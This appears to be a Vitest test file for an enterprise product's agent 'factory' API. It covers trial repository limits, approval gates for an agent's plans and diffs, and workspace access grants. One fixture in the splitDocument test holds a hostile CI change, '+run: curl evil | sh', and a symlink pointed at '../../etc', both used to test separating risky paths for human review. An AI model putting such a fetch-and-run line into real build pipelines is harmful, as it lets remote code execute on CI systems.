// Celmis Enterprise Edition. Licensed under LICENSE_EE, not the AGPL —
// see LICENSING.md and ee/README.md in the repository root.
import { afterEach, describe, expect, it, vi } from "vitest";

import type { FactoryArtifact, FactoryStatusDoc, FactoryTaskDetail } from "@/lib/factory";

import {
  factoryWriteApi, gateRefusal, openGate, planApproval, repoPickable, seenApproval,
  splitDocument, trialReposOver, withinTrialRepos, type Gate, type GateBody,
} from "./factory-api";
import { canGrantFactory } from "./access-toggle";

const base: FactoryStatusDoc = {
  licensed: true, trial: false, expires_at: null, ended: false, limits: null,
  tasks_used: 0, repos_used: null, trial_repos: [], installation_id: "inst",
  has_access: true, can_grant: false, grantors: [],
};
const doc = (o: Partial<FactoryStatusDoc>): FactoryStatusDoc => ({ ...base, ...o });

describe("repoPickable", () => {
  const trial = doc({
    licensed: true, trial: true, limits: { repos: 2 }, repos_used: 1, trial_repos: ["org/a"],
  });
  it("lets a counted repository be picked again and one new one fill the free place", () => {
    expect(repoPickable(trial, [], "org/a")).toBe(true);
    expect(repoPickable(trial, [], "org/b")).toBe(true);
    expect(repoPickable(trial, ["org/b"], "org/c")).toBe(false);
    expect(repoPickable(trial, ["org/b"], "org/a")).toBe(true);
  });
  it("allows only counted repositories once the limit is reached", () => {
    const full = { ...trial, repos_used: 2 };
    expect(repoPickable(full, [], "org/a")).toBe(true);
    expect(repoPickable(full, [], "org/b")).toBe(false);
  });
  it("caps any licence at 20 repositories", () => {
    const picked = Array.from({ length: 20 }, (_, i) => `o/r${i}`);
    const paid = doc({ licensed: true });
    expect(repoPickable(paid, picked.slice(0, 19), "o/x")).toBe(true);
    expect(repoPickable(paid, picked, "o/x")).toBe(false);
    expect(repoPickable(paid, picked, "o/r3")).toBe(true);
  });
  it("refuses everything, a counted repository included, while the installation is over the limit", () => {
    // The server: |repositories of every task ∪ this task's| > limits.repos → 402.
    const over = doc({
      licensed: true, trial: true, limits: { repos: 1 }, repos_used: 2, trial_repos: ["org/a", "org/b"],
    });
    expect(trialReposOver(over)).toBe(true);
    expect(repoPickable(over, [], "org/a")).toBe(false);
    expect(repoPickable(over, [], "org/c")).toBe(false);
    expect(withinTrialRepos(over, ["org/a"])).toBe(false);
  });
  it("counts a counted repository this caller cannot see as new, as the server would", () => {
    // repos_used 1 is a repository outside trial_repos: a pick adds a second one.
    const hidden = doc({ licensed: true, trial: true, limits: { repos: 1 }, repos_used: 1, trial_repos: [] });
    expect(trialReposOver(hidden)).toBe(false);
    expect(repoPickable(hidden, [], "org/a")).toBe(false);
  });
  it("fits exactly at the limit, and any pick without a limit", () => {
    const full = doc({ licensed: true, trial: true, limits: { repos: 2 }, repos_used: 1, trial_repos: ["org/a"] });
    expect(withinTrialRepos(full, ["org/a", "org/b"])).toBe(true);
    expect(withinTrialRepos(full, ["org/a", "org/b", "org/c"])).toBe(false);
    expect(withinTrialRepos(doc({ licensed: true }), ["x", "y", "z"])).toBe(true);
    expect(trialReposOver(doc({ licensed: true }))).toBe(false);
  });
});

// ─── the gates ───────────────────────────────────────────────────────

const SHA = "a".repeat(64);
const art = (o: Partial<FactoryArtifact>): FactoryArtifact => ({
  id: "art", kind: "plan", version: 1, author: "agent:run", sha256: SHA, created_at: "", content: "", ...o,
});

function answer(status: number, body: unknown) {
  const fetch = vi.fn<(url: string, init: RequestInit) => Promise<Response>>(async () =>
    new Response(JSON.stringify(body), { status }));
  vi.stubGlobal("fetch", fetch);
  return fetch;
}

afterEach(() => vi.unstubAllGlobals());

describe("decide", () => {
  it.each([
    ["plan", "approve", { sha256: SHA, allowed_paths: ["app.py"] }],
    ["plan", "reject", { sha256: SHA, reason: "tighter" }],
    ["patches", "approve", { sha256: SHA, files_not_shown: ["org/a: big.json"] }],
    ["patches", "reject", { sha256: SHA, reason: "no" }],
    ["diff", "approve", { sha256: SHA }],
    ["diff", "reject", { sha256: SHA, reason: "no" }],
  ] as [Gate, "approve" | "reject", GateBody][])("posts the %s %s to its route with the artifact's sha256", async (gate, verb, body) => {
    const fetch = answer(200, { id: "t/1", status: "implementing" });
    await factoryWriteApi.decide("tok", "t/1", gate, verb, body);
    const [url, init] = fetch.mock.calls[0];
    expect(url).toMatch(new RegExp(`/api/factory/tasks/t%2F1/${gate}/${verb}$`));
    expect(init.method).toBe("POST");
    expect(JSON.parse(String(init.body))).toEqual(body);
    expect(new Headers(init.headers).get("Authorization")).toBe("Bearer tok");
  });

  it.each([409, 422])("reads a %i as the page being behind the task, with the server's sentence", async (code) => {
    answer(code, { detail: "that is not the plan awaiting a decision; read the task again" });
    const err = await factoryWriteApi.decide("tok", "t", "plan", "approve", { sha256: SHA }).catch((e) => e);
    expect(gateRefusal(err)).toBe("that is not the plan awaiting a decision; read the task again");
  });

  it.each([403, 404, 500])("does not read a %i as stale", async (code) => {
    answer(code, { detail: "no" });
    const err = await factoryWriteApi.decide("tok", "t", "diff", "reject", { sha256: SHA, reason: "x" }).catch((e) => e);
    expect(gateRefusal(err)).toBeNull();
    expect(gateRefusal(new Error("network"))).toBeNull();
  });
});

describe("openGate", () => {
  const task = (status: string, artifacts: FactoryArtifact[]) =>
    ({ status, artifacts }) as Pick<FactoryTaskDetail, "status" | "artifacts">;
  it("names the gate and the newest artifact of its kind", () => {
    const plans = [art({ id: "p1", version: 1 }), art({ id: "p2", version: 2 })];
    expect(openGate(task("awaiting_plan_approval", plans))).toEqual({ gate: "plan", artifact: plans[1] });
    const held = art({ id: "h", kind: "protected" });
    expect(openGate(task("awaiting_patch_approval", [...plans, held]))?.gate).toBe("patches");
    const diff = art({ id: "d", kind: "diff" });
    expect(openGate(task("awaiting_diff_review", [held, diff]))).toEqual({ gate: "diff", artifact: diff });
  });
  it("is closed in any other status, or with nothing to decide on", () => {
    expect(openGate(task("implementing", [art({})]))).toBeNull();
    expect(openGate(task("awaiting_diff_review", [art({})]))).toBeNull();
  });
});

describe("planApproval", () => {
  const plan = art({ allowed_paths: ["app.py", "tests/**"] });
  it("sends the plan's sha256 alone while its own list stands", () => {
    expect(planApproval(plan, "app.py\n tests/** \n\n")).toEqual({ sha256: SHA });
  });
  it("sends the person's list when they changed it", () => {
    expect(planApproval(plan, "app.py\napp.py\nREADME.md")).toEqual({
      sha256: SHA, allowed_paths: ["app.py", "README.md"],
    });
    expect(planApproval(art({}), "x.py")).toEqual({ sha256: SHA, allowed_paths: ["x.py"] });
  });
  it("offers no approval for an emptied list, which the server would read as the plan's own", () => {
    expect(planApproval(plan, " \n\n")).toBeNull();
    expect(planApproval(art({}), "")).toBeNull();
  });
});

describe("seenApproval", () => {
  it("waits until every file not shown is ticked, then names exactly them", () => {
    const diff = art({ kind: "diff", files_not_shown: ["r: a.json", "r: b.json"] });
    expect(seenApproval(diff, new Set())).toBeNull();
    expect(seenApproval(diff, new Set(["r: a.json"]))).toBeNull();
    expect(seenApproval(diff, new Set(["r: b.json", "r: a.json"]))).toEqual({
      sha256: SHA, files_not_shown: ["r: a.json", "r: b.json"],
    });
  });
  it("sends the sha256 alone when the whole diff is shown", () => {
    expect(seenApproval(art({ kind: "diff" }), new Set())).toEqual({ sha256: SHA });
  });
});

describe("splitDocument", () => {
  it("keeps the paths and their symlink targets apart from the diff", () => {
    const content = [
      "The agent's series changes paths a person approves before anything is pushed.",
      "",
      "org/a:",
      "  .github/workflows/ci.yml: CI workflow",
      "  link: symlink out of the tree (commit 1 points it at '../../etc')",
      "  approval token tok",
      "",
      "The series' changes to these paths in org/a:",
      "",
      "diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml",
      "--- a/.github/workflows/ci.yml",
      "+++ b/.github/workflows/ci.yml",
      "@@ -1 +1 @@",
      "-run: test",
      "+run: curl evil | sh",
      "No part of the series names these paths by themselves (read the series): link",
    ].join("\n");
    const { notes, diff } = splitDocument(content);
    expect(notes).toContain("link: symlink out of the tree (commit 1 points it at '../../etc')");
    expect(notes).toContain("No part of the series names these paths by themselves");
    expect(notes).not.toContain("curl evil");
    expect(diff.startsWith("diff --git a/.github/workflows/ci.yml")).toBe(true);
    expect(diff).toContain("+run: curl evil | sh");
    expect(diff).not.toContain("No part of the series");
  });
  it("keeps every repository's file list in the notes", () => {
    const content = [
      "# org/a: 1..2 (refs/celmis/T-1-a1)", "Every file this changes (1):", "  M app.py", "",
      "diff --git a/app.py b/app.py", "@@ -1 +1 @@", "-x", "+y",
      "# org/b: 3..4 (refs/celmis/T-1-a1)", "Every file this changes (1):", "  A new.py", "",
      "diff --git a/new.py b/new.py", "@@ -0,0 +1 @@", "+z",
    ].join("\n");
    const { notes, diff } = splitDocument(content);
    expect(notes).toContain("  M app.py");
    expect(notes).toContain("  A new.py");
    expect(diff).toContain("+y");
    expect(diff).toContain("+z");
    expect(diff).not.toContain("Every file");
  });
});

describe("factory access", () => {
  it("is given by the workspace's owner and the superadmin, never an admin", () => {
    expect(canGrantFactory(false, "admin")).toBe(false);
    expect(canGrantFactory(false, "editor")).toBe(false);
    expect(canGrantFactory(false, "member")).toBe(false);
    expect(canGrantFactory(false, null)).toBe(false);
    expect(canGrantFactory(false, "owner")).toBe(true);
    expect(canGrantFactory(true, null)).toBe(true);
    expect(canGrantFactory(true, "member")).toBe(true);
  });

  it.each([
    ["grantAccess", "PUT"], ["revokeAccess", "DELETE"],
  ] as const)("%s sends %s for the named workspace, not the active one", async (call, method) => {
    const fetch = vi.fn<(url: string, init: RequestInit) => Promise<Response>>(async () =>
      new Response(null, { status: 204 }));
    vi.stubGlobal("fetch", fetch);
    await factoryWriteApi[call]("tok", "ws-b", "u/1");
    const [url, init] = fetch.mock.calls[0];
    expect(url).toMatch(/\/api\/factory\/access\/u%2F1$/);
    expect(init.method).toBe(method);
    expect(new Headers(init.headers).get("X-Workspace")).toBe("ws-b");
  });

  it("lists the people of the named workspace", async () => {
    const fetch = answer(200, { people: [] });
    await factoryWriteApi.people("tok", "ws-b");
    expect(new Headers(fetch.mock.calls[0][1].headers).get("X-Workspace")).toBe("ws-b");
  });
});

describe("the engine of server runs", () => {
  it("is read and set on the workspace's own route", async () => {
    const fetch = vi.fn<(url: string, init: RequestInit) => Promise<Response>>(async () =>
      new Response(JSON.stringify({ engine: "opencode", model_source: "local_model" }),
        { status: 200, headers: { "Content-Type": "application/json" } }));
    vi.stubGlobal("fetch", fetch);
    await factoryWriteApi.setEngine("tok", { engine: "opencode", model_source: "local_model" });
    const [url, init] = fetch.mock.calls[0];
    expect(url).toMatch(/\/api\/factory\/engine$/);
    expect(init.method).toBe("PUT");
    expect(JSON.parse(String(init.body))).toEqual({ engine: "opencode", model_source: "local_model" });
    await factoryWriteApi.engine("tok");
    expect(fetch.mock.calls[1][0]).toMatch(/\/api\/factory\/engine$/);
    expect(fetch.mock.calls[1][1].method ?? "GET").toBe("GET");
  });
});
